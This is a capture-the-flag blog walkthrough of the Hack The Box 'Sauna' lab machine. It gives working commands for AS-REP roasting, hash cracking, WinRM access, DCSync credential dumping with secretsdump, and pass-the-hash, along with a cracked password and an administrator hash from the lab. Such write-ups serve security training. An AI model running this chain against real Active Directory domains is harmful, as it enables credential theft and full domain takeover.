---
title: "Hackthebox Sauna Walkthrough"
description: "Hackthebox Sauna Walkthrough"
date: 2026-11-21 09:12:40 +0530
categories: [Walkthrough]
tags: [hackthebox,Sauna,Walkthrough,Windows]
image :
    path : /assets/img/sauna/banner.png
---

- Sauna is a Windows Easy Level Machine . the bank website leaks employee names that i turn into usernames , AS-REP roast to get fsmith , then find AutoLogon credentials for a service account that holds DCSync rights , which i use to dump the administrator hash .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a DC for `EGOTISTICAL-BANK.LOCAL` with IIS and WinRM . the site's about page lists the staff , which i convert into likely AD usernames .

```
$ nmap -sC -sV -p- 10.129.13.25 --min-rate=5000 -oN sauna.nmap

80/tcp   open  http  Microsoft IIS 10.0 ( Egotistical Bank :: Home )
5985/tcp open  http  WinRM
```

![](/assets/img/sauna/20251210180625.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i AS-REP roast the generated username list , and `fsmith` has pre-auth disabled , so i get a roastable hash and crack it .

```
$ impacket-GetNPUsers -dc-ip 10.129.13.25 EGOTISTICAL-BANK.local/ -usersfile user.txt
$ hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:...:Thestrokes23
```

- those creds get me a WinRM shell as fsmith and user.txt .

```
$ evil-winrm -i 10.129.13.25 -u fsmith -p Thestrokes23
*Evil-WinRM* PS C:\Users\FSmith\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- winPEAS finds AutoLogon credentials in the registry for a loan-manager service account .

```
DefaultUserName  : EGOTISTICALBANK\svc_loanmanager
DefaultPassword  : Moneymakestheworldgoround!
```

- BloodHound shows `svc_loanmgr` has the `GetChanges` / `GetChangesAll` rights , i.e. DCSync . so i dump the NTDS as that account and grab the administrator hash .

```
$ impacket-secretsdump 'svc_loanmgr':'Moneymakestheworldgoround!'@10.129.13.25
Administrator:500:...:823452073d75b9d1cf70ebdf86c7f98e:::
```

- a pass-the-hash as administrator over WinRM gives me root.txt .

```
$ evil-winrm -i 10.129.13.25 -u Administrator -H 823452073d75b9d1cf70ebdf86c7f98e
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

- Sauna done . staff names from the website turned into an AS-REP roast for fsmith , AutoLogon creds for svc_loanmgr , and that account's DCSync rights abused to dump the domain .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
